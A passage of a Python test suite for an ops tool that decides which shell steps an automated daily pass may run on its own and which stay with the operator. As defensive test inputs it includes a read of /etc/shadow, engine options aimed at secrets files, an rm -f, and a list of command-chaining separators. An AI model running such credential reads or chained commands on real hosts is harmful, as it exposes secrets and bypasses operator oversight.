    # moves both, and `-pMemoryMax` parses to the same name as `-p MemoryMax`.
    assert ops_daily.AGENTBOARD_PROPERTIES == ("MemoryMax", "MemoryHigh", "MemoryPeak", "NRestarts"), (
        "read_agentboard_cgroup unpacks these positionally as hard, soft, peak, restarts -- move both"
    )
    spelled_out = "systemctl show zaccess-agentboard.service -p MemoryMax -p MemoryHigh -p MemoryPeak -p NRestarts"
    assert body == spelled_out, body
    assert not any(sep in body for sep in (";", "&&", "||", "|", "`", "$(", "\n")), f"the read is chained: {body}"
    assert all(
        tok == "systemctl" or tok == "show" or tok.startswith("-p") or tok == ops_daily.AGENTBOARD_UNIT or tok[0].isupper()
        for tok in body.split()
    ), body


_OPS_LEDGER = "/var/lib/zcrypto-ops/capture-reconciled/reconcile-ledger.jsonl"


def _recording_into(seen: list[str]):
    """A resolver that answers like `_identity` and records the host it was handed."""

    def _recording(target, operands):
        seen.append(target)
        return list(operands)

    return _recording


def test_a_quoted_ssh_payload_is_re_scanned_as_a_command_line_on_its_target():
    """The runbook writes a remote read as `ssh hp "sudo cat <path>"` (`infra/runbooks/ops.md`): the
    payload is one token to the scanner, so without a re-scan default-deny prepares a read the same
    shape admits unquoted."""
    assert ops_daily.classify_action(f"ssh hp sudo cat {_OPS_LEDGER}", host="hp", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    assert ops_daily.classify_action(f'ssh hp "sudo cat {_OPS_LEDGER}"', host="hp", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    assert (
        ops_daily.classify_action('ssh hp "sudo rm -f /tmp/gate-cache.json"', host="hp", resolve=_identity)
        is ops_daily.Tier.PREPARED
    )
    assert ops_daily.classify_action('ssh hp "sudo cat $HOME/x"', host="hp", resolve=_identity) is ops_daily.Tier.PREPARED
    assert ops_daily.classify_action('ssh hp "sudo cat /etc/shadow"', host="hp", resolve=_identity) is ops_daily.Tier.PREPARED
    seen: list[str] = []
    _recording = _recording_into(seen)
    assert (
        ops_daily.classify_action(f'ssh hp "sudo cat {_OPS_LEDGER}"', host="zcrypto", resolve=_recording)
        is ops_daily.Tier.AUTONOMOUS
    )
    assert seen == ["hp"], f"the payload resolves on the ssh target, not the outer host: {seen}"


def test_quoting_admits_nothing_the_same_text_is_refused_for_unquoted():
    """The protected-objects veto reads the span's whole text; a re-scan must keep reading it, or a
    quoted payload slips a telemetry restart past a pipeline that names the engine."""
    quoted = 'ssh hp "sudo docker restart grafana-alloy" | grep -c zcrypto-engine'
    assert ops_daily.classify_action(quoted.replace('"', ""), host="hp", resolve=_identity) is ops_daily.Tier.PREPARED
    assert ops_daily.classify_action(quoted, host="hp", resolve=_identity) is ops_daily.Tier.PREPARED
    assert (
        ops_daily.classify_action('ssh hp "sudo docker restart grafana-alloy"', host="hp", resolve=_identity)
        is ops_daily.Tier.AUTONOMOUS
    )


@pytest.mark.parametrize("host", ["ops", "hp", "zcrypto-ops"])
def test_the_ops_host_answers_both_kinds_of_step_under_either_of_its_names(host):
    """`Alert.hosts` prints the metrics label `ops` while a step spells the ssh name `hp`: neither
    spelling may lose a tier."""
    seen: list[str] = []
    _recording = _recording_into(seen)
    assert (
        ops_daily.classify_action("sudo docker restart grafana-alloy", host=host, resolve=_recording) is ops_daily.Tier.AUTONOMOUS
    )
    assert ops_daily.classify_action(f"sudo cat {_OPS_LEDGER}", host=host, resolve=_recording) is ops_daily.Tier.AUTONOMOUS
    assert seen and set(seen) == {"hp"}, f"the resolver must ssh to the alias, it was given {seen}"
    assert (
        ops_daily.classify_action("ssh hp sudo docker restart grafana-alloy", host=None, resolve=_recording)
        is ops_daily.Tier.AUTONOMOUS
    )


def test_the_ssh_aliases_are_the_fleet_tables_and_the_label_is_alloys():
    """The mapping is hand-kept: `fleet.md`'s bare-name rows are where a host or its destination
    changes, and the ops role's Alloy sets the `ops` label."""
    repo = Path(__file__).resolve().parents[1]
    table = (repo / "docs/reference/fleet.md").read_text()
    rows = host_run_sh.fleet_ssh_aliases(table)
    nodes = {"zcrypto-valkey1", "zcrypto-valkey2", "zcrypto-valkey3", "zcrypto-mon", "zcrypto-hc"}
    assert set(rows) == {"zcrypto", "zcrypto-red", "zcrypto-ops", "nas", "zaccess"} | nodes, rows
    for fleet_host, destination in rows.items():
        assert ops_daily.ssh_alias(fleet_host) == destination, (fleet_host, destination)
        assert ops_daily.host_label(destination) == ops_daily.host_label(fleet_host), (fleet_host, destination)
    assert set(ops_daily._SSH_ALIASES) == {ops_daily.host_label(h) for h in rows if ops_daily.ssh_alias(h) != h}
    alloy = (repo / "infra/ansible/roles/ops/files/config.alloy").read_text()
    assert any(line.strip().startswith('host = "ops"') for line in alloy.splitlines())


def _published_ssh_stanzas(repo: Path) -> dict[str, dict[str, str]]:
    doc = (repo / "infra/external-systems.md").read_text()
    block = re.search(r"^\*\*SSH config\*\*$.*?^```\n(.*?)^```$", doc, re.M | re.S)
    assert block, "infra/external-systems.md carries no fenced block under **SSH config**"
    stanzas: dict[str, dict[str, str]] = {}
    current: dict[str, str] | None = None
    for line in block.group(1).splitlines():
        if line.startswith("Host "):
            current = stanzas.setdefault(line.split(None, 1)[1], {})
        elif line.strip():
            assert current is not None and line.startswith(" "), line
            key, value = line.split(None, 1)
            assert key not in current, (line, current)
            current[key] = value
    return stanzas


def test_every_published_ssh_destination_has_a_stanza_and_the_linode_nodes_match_the_inventory():
    repo = Path(__file__).resolve().parents[1]
    rows = host_run_sh.fleet_ssh_aliases((repo / "docs/reference/fleet.md").read_text())
    stanzas = _published_ssh_stanzas(repo)
    for fleet_host, destination in rows.items():
        assert destination in stanzas, (fleet_host, destination, sorted(stanzas))
    ansible = repo / "infra/ansible"
    groups = {
        "zaccess": "access_host",
        "zcrypto-valkey1": "cache_host",
        "zcrypto-valkey2": "cache_host",
        "zcrypto-valkey3": "cache_host",
        "zcrypto-mon": "mon_host",
        "zcrypto-hc": "hc_host",
    }
    for node, group_name in groups.items():
        group = yaml.safe_load((ansible / f"group_vars/{group_name}/vars.yml").read_text())
        stanza = stanzas[rows[node]]
        host_vars = yaml.safe_load((ansible / f"host_vars/{node}/vars.yml").read_text())
        assert stanza["HostName"] == host_vars["ansible_host"], (node, stanza)
        assert stanza["Port"] == str(group["ansible_port"]), (node, stanza)
        assert stanza["User"] == group["ansible_user"], (node, stanza)
        assert stanza.get("IdentitiesOnly") == "yes", (node, stanza)
        key_file = re.search(r"files/(deploy_[a-z0-9-]+_ed25519)\.pub", host_vars["deploy_authorized_key"]).group(1)
        assert stanza["IdentityFile"] == f"~/.ssh/{key_file}", (node, stanza)


@pytest.mark.parametrize("host", ["zcrypto-valkey1", "db1"])
def test_a_cache_node_is_a_telemetry_host_under_either_of_its_names(host):
    step = "sudo docker restart grafana-alloy"
    assert ops_daily.classify_action(step, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    assert ops_daily.classify_action(f"ssh db1 {step}", host=None, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "step",
    [
        "sudo docker restart zcrypto-valkey",
        "sudo docker stop zcrypto-sentinel",
        "ssh db2 sudo docker restart zcrypto-valkey",
        "sudo systemctl restart zcrypto-cache.service",
        "sudo systemctl stop zcrypto-cache.service",
        "sudo systemctl start zcrypto-cache",
        "ssh db2 sudo systemctl restart zcrypto-cache.service",
        "sudo systemctl restart wg-quick@zcache0",
    ],
)
def test_a_cache_daemon_restart_is_never_the_passs_own(step):
    """Restarting, stopping or starting Valkey and Sentinel, by container or through their unit, is a replication event, a
    failover when the node holds the primary, and so is restarting the mesh tunnel replication runs over: each stays the
    operator's."""
    assert ops_daily.classify_action(step, host="zcrypto-valkey1", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    ("step", "host"),
    [
        ("sudo systemctl restart docker", "zcrypto-valkey1"),
        ("sudo systemctl stop docker.service", "zcrypto-valkey1"),
        ("ssh db1 sudo systemctl restart docker", None),
        ("sudo docker restart 3f2a9c1b", "zcrypto-valkey1"),
        ("sudo systemctl restart tailscaled", "zcrypto-valkey1"),
        ("sudo docker restart valkey", "zcrypto-valkey1"),
        ("sudo systemctl start zcrypto-clock-offset.timer", "zcrypto-valkey1"),
        ("sudo systemctl restart docker.socket", "zcrypto-valkey1"),
    ],
)
def test_on_a_cache_node_a_restart_that_is_not_alloy_is_the_operators(step, host):
    assert ops_daily.classify_action(step, host=host, resolve=_identity) is ops_daily.Tier.PREPARED


def test_the_cache_allowlist_leaves_a_daemon_restart_on_ops_autonomous():
    assert ops_daily.classify_action("sudo systemctl restart docker", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize("host", ["zcrypto-mon", "mon"])
def test_the_observability_node_is_a_telemetry_host_under_either_of_its_names(host):
    step = "sudo systemctl restart alloy"
    assert ops_daily.classify_action(step, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    assert ops_daily.classify_action(f"ssh mon {step}", host=None, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    ("step", "host"),
    [
        ("sudo systemctl restart prometheus", "zcrypto-mon"),
        ("sudo systemctl restart loki", "zcrypto-mon"),
        ("sudo systemctl restart loki.service", "zcrypto-mon"),
        ("sudo systemctl stop grafana-server", "zcrypto-mon"),
        ("sudo systemctl start grafana-server", "zcrypto-mon"),
        ("sudo systemctl restart caddy", "zcrypto-mon"),
        ("ssh mon sudo systemctl restart prometheus", None),
        ("sudo systemctl restart alloy prometheus", "zcrypto-mon"),
        ("sudo systemctl start zcrypto-mon-selfcheck.timer", "zcrypto-mon"),
        ("sudo systemctl restart systemd-journald.socket", "zcrypto-mon"),
    ],
)
def test_on_the_observability_node_a_restart_that_is_not_alloy_is_the_operators(step, host):
    assert ops_daily.classify_action(step, host=host, resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize("host", ["zcrypto-hc", "hc"])
def test_the_dead_man_node_is_a_telemetry_host_under_either_of_its_names(host):
    step = "sudo systemctl restart alloy"
    assert ops_daily.classify_action(step, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    assert ops_daily.classify_action(f"ssh hc {step}", host=None, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize("host", ["zcrypto-hc", "hc"])
@pytest.mark.parametrize(
    "step",
    [
        "sudo systemctl restart zcrypto-hc",
        "sudo systemctl stop zcrypto-hc",
        "sudo systemctl start zcrypto-hc",
        "sudo docker restart zcrypto-hc",
        "sudo docker stop zcrypto-hc",
        "sudo systemctl restart caddy",
        "sudo systemctl start zcrypto-sqlite-backup.service",
        "sudo systemctl start zcrypto-sqlite-backup.timer",
        "sudo systemctl restart docker.socket",
    ],
)
def test_on_the_dead_man_node_a_restart_that_is_not_alloy_is_the_operators(step, host):
    assert ops_daily.classify_action(step, host=host, resolve=_identity) is ops_daily.Tier.PREPARED


def test_through_its_alias_a_stop_of_the_dead_man_service_is_the_operators():
    step = "ssh hc sudo systemctl stop zcrypto-hc.service"
    assert ops_daily.classify_action(step, host=None, resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    ("step", "host", "tier"),
    [
        ("ssh access systemctl restart wg-quick@wg0", None, ops_daily.Tier.PREPARED),
        ("ssh access sudo systemctl restart wg-quick@zaccess0", None, ops_daily.Tier.PREPARED),
        ("ssh access sudo systemctl restart caddy", None, ops_daily.Tier.PREPARED),
        ("ssh access sudo systemctl restart alloy", None, ops_daily.Tier.AUTONOMOUS),
        ("sudo systemctl restart caddy", "zaccess", ops_daily.Tier.PREPARED),
        ("sudo systemctl restart alloy", "access", ops_daily.Tier.AUTONOMOUS),
        ("sudo systemctl start zaccess-probe.timer", "zaccess", ops_daily.Tier.PREPARED),
        ("sudo systemctl restart zaccess-ssh-proxy.socket", "access", ops_daily.Tier.PREPARED),
    ],
)
def test_on_the_bridgehead_only_alloys_restart_is_the_passs_own_under_either_of_its_names(step, host, tier):
    assert ops_daily.classify_action(step, host=host, resolve=_identity) is tier


def test_the_ops_end_of_the_bridgeheads_tunnel_stays_the_passs_own():
    step = "ssh hp sudo systemctl restart wg-quick@zaccess0"
    assert ops_daily.classify_action(step, host=None, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


# --- the `zcrypto engine` read shapes: one flag table per sub, held to the CLI's own options ---------------------

_ENGINE_READS = [
    "zcrypto engine exec-status --state-dir /var/lib/zcrypto-engine",
    "zcrypto engine report --journal-dir /mnt/zhao-crypto/engine-journal",
    "zcrypto engine decompose --journal-dir /mnt/zhao-crypto/engine-journal --since 2026-09-01 --until 2026-09-19 --json",
    "zcrypto engine accum-replay --minimums data/refdata/pairs.json --nav 10000.5 --json",
    # A flag repeated: click keeps the last, and every occurrence is held to the same value class, so no
    # repeat can carry a value the first one's class refused.
    "zcrypto engine accum-replay --nav 10000.5 --nav 20000 --json",
    "zcrypto engine tracking-report --gate-from 2026-W37 --simulated-fills --json",
    "zcrypto engine soak-check --journal-dir /mnt/zhao-crypto/engine-journal --store-dir /tmp/soak/store"
    " --canonical-dir /srv/ohlc-full --fee-per-side 0.006 --band 0.9 --floor 30 --null both --path fast",
    "sudo docker exec zcrypto-engine zcrypto engine soak-check",
]


@pytest.mark.parametrize("cmd", _ENGINE_READS)
def test_each_engine_read_sub_is_autonomous_with_its_own_options(cmd):
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


# Every real option the table leaves out, with the reason it is out.
_ENGINE_OPTIONS_LEFT_OUT = {
    "soak-check": {
        "--json": "writes the path it names",
        "--registry": "`_load_registry_record` prints a line that is JSON but not an object",
    },
    "tracking-report": {"--ledger-export": "`read_ledger_export` prints the header line of the file it refuses"},
}


@pytest.mark.parametrize(
    "cmd",
    [
        "zcrypto engine soak-check --json /tmp/out.json",
        "zcrypto engine soak-check --json=/tmp/out.json",
        "zcrypto engine soak-check --json /var/lib/zcrypto-engine/exec/armed",
        # The CLI refuses a valueless `--json` here; a shape that admitted it would vouch for a form that cannot run.
        "zcrypto engine soak-check --json",
        "zcrypto engine soak-check --registry /etc/zcrypto-ops/alloy/alloy-secrets.env",
        # The same excluded option inside the container: the docker-exec prefix is stripped and the sub's own
        # table decides, so the exclusion cannot be walked around by moving the command one hop inward.
        "sudo docker exec zcrypto-engine zcrypto engine soak-check --registry /etc/zcrypto-ops/alloy/alloy-secrets.env",
        "zcrypto engine tracking-report --ledger-export /opt/zcrypto-capture/logship-secrets.env",
        # `--since` is a real `decompose` option the sub cannot parse: `strptime(raw, "%Y-%m-%d")`, hence `_DAY`.
        "zcrypto engine decompose --since 24h",
        # Options of a sibling sub.
        "zcrypto engine report --since 24h",
        "zcrypto engine report --date 2026-09-19 --pair XBTEUR",
        "zcrypto engine exec-status --journal-dir /mnt/zhao-crypto/engine-journal",
        "zcrypto engine decompose --nav 10000",
        # Not reads at all, so no table names them. Every write sub with options of its own is here, each in
        # its own real shape: the read table is held to being a SUBSET of the CLI's subs, so adding one of
        # these to it would leave that guard green while the sub's own writes classified AUTONOMOUS.
        "zcrypto engine cycle --at 2026-09-19T12:00:00+00:00 --replace",
        "zcrypto engine gate-export --textfile /tmp/gate.prom",
        "zcrypto engine flatten --state-dir /var/lib/zcrypto-engine --execute",
        "zcrypto engine replay --date 2026-09-19 --journal-dir /mnt/zhao-crypto/engine-journal",
    ],
)
def test_an_engine_write_a_content_echoing_file_and_a_foreign_option_stay_prepared(cmd):
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


def _engine_cli_options(group=None) -> dict[str, dict[str, bool]]:
    """`{sub: {option: is_flag}}` for every `zcrypto engine` command, read off the Typer app itself.

    BOTH spellings of a negatable flag: click keeps `--no-x` in `secondary_opts`, so a reader of `opts` alone
    calls `--no-x` an option the CLI does not have -- and the caller below, which demands that every real
    option the shape table omits be named in `_ENGINE_OPTIONS_LEFT_OUT`, would stop asking for it."""
    import typer

    from cli.engine.command import engine_app

    group = group if group is not None else typer.main.get_command(engine_app)
    return {
        name: {
            opt: param.is_flag
            for param in sub.params
            if param.param_type_name == "option"
            for opt in (*param.opts, *param.secondary_opts)
        }
        for name, sub in group.commands.items()
    }


def test_both_spellings_of_a_negatable_flag_are_read_as_real_options():
    """No `zcrypto engine` sub is negatable today, so only a hand-built command reaches this arm -- and without
    it the first one added would be a real option the shape table omits with nothing making anyone name it."""
    import click

    @click.command("sub")
    @click.option("--armed/--no-armed", default=False)
    def sub():
        pass

    assert _engine_cli_options(click.Group("engine", commands={"sub": sub})) == {"sub": {"--armed": True, "--no-armed": True}}


def test_the_engine_read_shapes_are_the_clis_own_options():
    """The table and the CLI are two hand-written lists of the same options, so the CLI decides the table."""
    real = _engine_cli_options()
    assert set(ops_daily._ZCRYPTO_READ_FLAGS) <= set(real), set(ops_daily._ZCRYPTO_READ_FLAGS) - set(real)
    for sub, flags in ops_daily._ZCRYPTO_READ_FLAGS.items():
        assert set(flags) <= set(real[sub]), (sub, set(flags) - set(real[sub]))
        for flag, spec in flags.items():
            assert (spec is None) == real[sub][flag], (sub, flag, spec, real[sub][flag])
        assert set(real[sub]) - set(flags) == set(_ENGINE_OPTIONS_LEFT_OUT.get(sub, {})), (sub, set(real[sub]) - set(flags))


# --- the rolling canonical's head on the hub: its newest line, its chain, its files, and the day it is held at ---------


_TWO = ("BTC/EUR", "ETH/BTC")
HEAD = SEAM + timedelta(days=2)
HELD = HEAD + timedelta(days=1)


def _hub(where: Path, **kw) -> Path:
    """A rolling set written by hand under `where`, its newest line HEAD unless `days` says otherwise."""
    root = where / "ohlc-rolling"
    write_chain(root, **kw)
    return root


def _final_at(tape: Path, pair: str, day: date) -> Path:
    return tape / pair / f"{day:%Y}" / f"{day:%m}" / f"{day:%d}.parquet"


def _final(tape: Path, pair: str, day: date) -> Path:
    """A tape-bars final in its own layout; the row reads where finals are, never their bytes."""
    final = _final_at(tape, pair, day)
    final.parent.mkdir(parents=True, exist_ok=True)
    final.write_bytes(b"final")
    return final


def _tape(where: Path, pairs: tuple[str, ...], first: date, last: date) -> Path:
    tape = where / "tape-bars"
    tape.mkdir(parents=True, exist_ok=True)
    for pair in pairs:
        for n in range((last - first).days + 1):
            _final(tape, pair, first + timedelta(days=n))
    return tape


def _at(day: date, hour: int = 12) -> datetime:
    return datetime(day.year, day.month, day.day, hour, tzinfo=timezone.utc)


def _sha12(root: Path, day: date) -> str:
    return hashlib.sha256((root / f"index/{day:%Y}/{day:%m}/{day:%d}.json").read_bytes()).hexdigest()[:12]


def test_the_rolling_head_is_ok_three_days_back(passing_rolling_head, tmp_path):
    root = _hub(tmp_path)
    tape = _tape(tmp_path, _TWO, SEAM, HEAD)

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=3), 23), root=root, tape_root=tape)

    assert check.name == "rolling canonical head"
    assert check.ok, check.value
    assert check.value == f"head {HEAD}, 3 days old, line {_sha12(root, HEAD)}"


def test_a_rolling_head_four_days_back_fails(passing_rolling_head, tmp_path):
    root = _hub(tmp_path)
    tape = _tape(tmp_path, _TWO, SEAM, HEAD)

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=4), 0), root=root, tape_root=tape)

    assert not check.ok
    assert check.value == (
        f"held at {HEAD}, 4 days old, line {_sha12(root, HEAD)}: BTC/EUR, ETH/BTC have no tape-bars final for {HELD} under {tape}"
    )


def test_a_rolling_head_whose_prev_disagrees_fails(passing_rolling_head, tmp_path):
    root = _hub(tmp_path)
    tape = _tape(tmp_path, _TWO, SEAM, HEAD)
    newest = root / "index/2026/10/03.json"
    line = json.loads(newest.read_bytes())
    line["prev"] = ("1" if line["prev"][0] == "0" else "0") + line["prev"][1:]
    newest.write_bytes(line_bytes(line))

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=1)), root=root, tape_root=tape)

    assert not check.ok
    assert not check.value.startswith("unreadable:"), check.value
    assert check.value == "index/2026/10/03.json: its prev is not the sha256 of index/2026/10/02.json"


def test_a_rolling_head_naming_an_absent_file_fails(passing_rolling_head, tmp_path):
    root = _hub(tmp_path)
    tape = _tape(tmp_path, _TWO, SEAM, HEAD)
    (root / "days/BTC/EUR/2026/10/03.parquet").unlink()

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=1)), root=root, tape_root=tape)

    assert not check.ok
    assert not check.value.startswith("unreadable:"), check.value
    assert check.value == f"index/2026/10/03.json: days/BTC/EUR/2026/10/03.parquet is listed and absent from {root}"


def test_a_rolling_head_file_with_a_flipped_byte_fails(passing_rolling_head, tmp_path):
    root = _hub(tmp_path)
    tape = _tape(tmp_path, _TWO, SEAM, HEAD)
    path = root / "days/ETH/BTC/2026/10/03.parquet"
    data = bytearray(path.read_bytes())
    data[len(data) // 2] ^= 0xFF
    path.write_bytes(bytes(data))

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=1)), root=root, tape_root=tape)

    assert not check.ok
    assert not check.value.startswith("unreadable:"), check.value
    assert check.value == "index/2026/10/03.json: days/ETH/BTC/2026/10/03.parquet does not hash to its listing"


@pytest.mark.skipif(os.geteuid() == 0, reason="root bypasses directory permissions")
def test_an_unreadable_rolling_hub_is_unreadable_not_ok(passing_rolling_head, tmp_path):
    tape = _tape(tmp_path, _TWO, SEAM, HEAD)
    unstaged = tmp_path / "unstaged"
    unstaged.mkdir()

    for root in (tmp_path / "absent", unstaged):
        check = passing_rolling_head(now=_at(HEAD), root=root, tape_root=tape)

        assert not check.ok, root
        assert check.value == f"unreadable: {root} holds no index/"

    root = _hub(tmp_path, days=2)
    newest = SEAM + timedelta(days=1)
    for unlistable in (root / "index", root / "index/2026/10"):
        os.chmod(unlistable, 0o000)
        try:
            check = passing_rolling_head(now=_at(newest), root=root, tape_root=tape)
        finally:
            os.chmod(unlistable, 0o755)

        assert not check.ok, unlistable
        assert check.value.startswith("unreadable:"), check.value
        assert str(unlistable) in check.value


def test_the_rolling_row_reaches_the_verdict_the_pass_prints(monkeypatch, capsys):
    monkeypatch.setattr(ops_daily.grafana_auth, "vault_var", lambda name, vault_file: "tok")
    monkeypatch.setattr(ops_daily, "read_alerts", lambda *a, **k: ops_daily.AlertsRead())
    monkeypatch.setattr(ops_daily, "read_logs", lambda *a, **k: ops_daily.LogsRead())
    monkeypatch.setattr(ops_daily, "read_deadmen", lambda *a, **k: ops_daily.DeadmenRead(via_prometheus=0.0))
    monkeypatch.setattr(ops_daily, "read_verdict", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_deploys", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "read_reminders", lambda *a, **k: ops_daily.RemindersRead())
    monkeypatch.setattr(ops_daily, "host_read", _host_answering(StampEpoch=str(int(datetime.now(timezone.utc).timestamp()))))
    monkeypatch.setattr(ops_daily, "soak_run", _soak_answering(_a_current_soak_payload()))

    def answering(ok: bool, value: str):
        def read(*, now, root, tape_root):
            assert (root, tape_root) == (ops_daily.ROLLING_HUB, ops_daily.ROLLING_TAPE)
            return ops_daily.Check(ops_daily.ROLLING_CHECK, str(root), ok=ok, value=value)

        return read

    monkeypatch.setattr(ops_daily, "read_rolling_head", answering(True, "head 2026-10-07, 2 days old, line 0123456789ab"))
    assert ops_daily.main(["report"]) == 0
    assert "- PASS rolling canonical head: head 2026-10-07, 2 days old" in capsys.readouterr().out

    held = "held at 2026-10-03, 6 days old, line 0123456789ab: BTC/EUR has no tape-bars final for 2026-10-04"
    monkeypatch.setattr(ops_daily, "read_rolling_head", answering(False, held))
    assert ops_daily.main(["report"]) == 1
    assert f"- FAIL rolling canonical head: {held}" in capsys.readouterr().out

    monkeypatch.setattr(ops_daily, "read_rolling_head", answering(False, f"unreadable: {ops_daily.ROLLING_HUB} holds no index/"))
    assert ops_daily.main(["report"]) == 2
    assert f"- rolling canonical head could not be read: {ops_daily.ROLLING_HUB} holds no index/" in capsys.readouterr().out


def test_the_rolling_verify_is_an_autonomous_read_on_ops():
    command = "uv run zcrypto data rolling verify --root /mnt/zhao-crypto/hot/ohlc-rolling --as-of 2026-10-07"
    assert ops_daily.classify_action(command, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def _held_on_one_pair(where: Path) -> tuple[Path, Path]:
    """The set at HEAD, BTC/EUR's tape stopping there and ETH/BTC's running on past HELD."""
    root = _hub(where)
    _tape(where, ("BTC/EUR",), SEAM, HEAD)
    return root, _tape(where, ("ETH/BTC",), SEAM, HELD + timedelta(days=20))


def test_a_day_held_thirteen_days_past_its_publication_reads_as_held(passing_rolling_head, tmp_path):
    root, tape = _held_on_one_pair(tmp_path)

    check = passing_rolling_head(now=_at(HELD + timedelta(days=2 + 13)), root=root, tape_root=tape)

    assert not check.ok
    assert check.value == (
        f"held at {HEAD}, 16 days old, line {_sha12(root, HEAD)}: BTC/EUR has no tape-bars final for {HELD} under {tape}"
    )


def test_a_day_held_fourteen_days_past_its_publication_is_an_attention_line_naming_the_pair(passing_rolling_head, tmp_path):
    root, tape = _held_on_one_pair(tmp_path)

    check = passing_rolling_head(now=_at(HELD + timedelta(days=2 + 14)), root=root, tape_root=tape)

    assert not check.ok
    assert check.value == (
        f"the owner decides for {HELD}: BTC/EUR has no tape-bars final for it under {tape}, 14 days past its publication "
        f"on {HELD + timedelta(days=2)}; close it from {HELD}, or wait (head {HEAD}, line {_sha12(root, HEAD)})"
    )


def test_a_closed_pair_is_never_named_by_the_held_state_or_the_attention_line(passing_rolling_head, tmp_path):
    root = _hub(tmp_path, pairs=("BTC/EUR", "DOT/EUR", "ETH/BTC", "ETH/EUR"), closed={HEAD: {"DOT/EUR"}})
    _tape(tmp_path, ("DOT/EUR",), SEAM, HEAD - timedelta(days=1))
    tape = _tape(tmp_path, ("BTC/EUR", "ETH/BTC", "ETH/EUR"), SEAM, HELD)
    now = _at(HELD + timedelta(days=2 + 14))

    check = passing_rolling_head(now=now, root=root, tape_root=tape)

    assert not check.ok
    assert check.value == (
        f"held at {HEAD}, 17 days old, line {_sha12(root, HEAD)}: no pair lacks a tape-bars final for {HELD} under {tape}, "
        "so the extension or the hub's pull is behind"
    )

    for pair in ("BTC/EUR", "ETH/EUR"):
        _final_at(tape, pair, HELD).unlink()
    check = passing_rolling_head(now=now, root=root, tape_root=tape)

    assert not check.ok
    assert check.value.startswith(f"the owner decides for {HELD}: BTC/EUR, ETH/EUR have no tape-bars final for it"), check.value
    assert "DOT/EUR" not in check.value


def test_an_ended_set_reads_as_its_own_state(passing_rolling_head, tmp_path):
    root = _hub(tmp_path / "all-closed", closed={HEAD: set(_TWO)})
    tape = _tape(tmp_path / "all-closed", _TWO, SEAM, HEAD - timedelta(days=1))

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=1)), root=root, tape_root=tape)

    assert not check.ok
    assert check.value == (
        f"ended at {HEAD}, line {_sha12(root, HEAD)}: the line closes every pair and no tape-bars final under {tape} "
        "is dated after it"
    )

    newest = SEAM + timedelta(days=4)
    every = {SEAM + timedelta(days=n): set(_TWO) for n in (1, 2, 3)}
    reopened = _hub(tmp_path / "reopened", days=5, closed=every | {newest: {"BTC/EUR"}})
    reopened_tape = _tape(tmp_path / "reopened", _TWO, SEAM, SEAM)
    _final(reopened_tape, "ETH/BTC", newest)

    check = passing_rolling_head(now=_at(newest + timedelta(days=1)), root=reopened, tape_root=reopened_tape)

    assert check.ok, check.value
    assert check.value == f"head {newest}, 1 day old, line {_sha12(reopened, newest)}"

    _final(tape, "ETH/BTC", HEAD + timedelta(days=3))

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=5)), root=root, tape_root=tape)

    assert not check.ok
    assert check.value == (
        f"held at {HEAD}, 5 days old, line {_sha12(root, HEAD)}: no pair lacks a tape-bars final for {HELD} under {tape}, "
        "so the extension or the hub's pull is behind"
    )


@pytest.mark.skipif(os.geteuid() == 0, reason="root bypasses directory permissions")
def test_an_unlistable_tape_reads_as_unreadable(passing_rolling_head, tmp_path):
    root = _hub(tmp_path / "all-closed", closed={HEAD: set(_TWO)})
    tape = tmp_path / "all-closed" / "tape-bars"

    check = passing_rolling_head(now=_at(HEAD + timedelta(days=1)), root=root, tape_root=tape)

    assert not check.ok
    assert check.value.startswith("unreadable:"), check.value
    assert str(tape) in check.value

    _tape(tmp_path / "all-closed", _TWO, SEAM, HEAD - timedelta(days=1))
    month = _final(tape, "ETH/BTC", HEAD + timedelta(days=3)).parent
    os.chmod(month, 0o000)
    try:
        check = passing_rolling_head(now=_at(HEAD + timedelta(days=1)), root=root, tape_root=tape)
    finally:
        os.chmod(month, 0o755)

    assert not check.ok
    assert check.value.startswith("unreadable:"), check.value
    assert str(month) in check.value

    root = _hub(tmp_path / "held")
    tape = _tape(tmp_path / "held", _TWO, SEAM, HELD)
    month = _final_at(tape, "BTC/EUR", HELD).parent
    os.chmod(month, 0o000)
    try:
        check = passing_rolling_head(now=_at(HEAD + timedelta(days=5)), root=root, tape_root=tape)
    finally:
        os.chmod(month, 0o755)

    assert not check.ok
    assert check.value.startswith("unreadable:"), check.value
    assert str(month) in check.value and "no tape-bars final" not in check.value


def test_the_rolling_writers_carry_a_destructive_token():
    close = (
        "uv run zcrypto data rolling extend --tape-root /var/lib/zcrypto-ops/tape-bars "
        "--out /var/lib/zcrypto-ops/hot-out/ohlc-rolling --staging /var/lib/zcrypto-ops/hot-out-staging "
        "--close-pair DOT/EUR --from 2026-11-14 --owner-word x --owner-date 2026-11-30"
    )
    base = (
        "uv run zcrypto data rolling base --source /mnt/zhao-crypto/hot/ohlc-15m-20261007 "
        "--out /var/lib/zcrypto-ops/hot-out/ohlc-rolling --staging /var/lib/zcrypto-ops/hot-out-staging"
    )
    verify = "uv run zcrypto data rolling verify --root /mnt/zhao-crypto/hot/ohlc-rolling --as-of 2026-10-07"

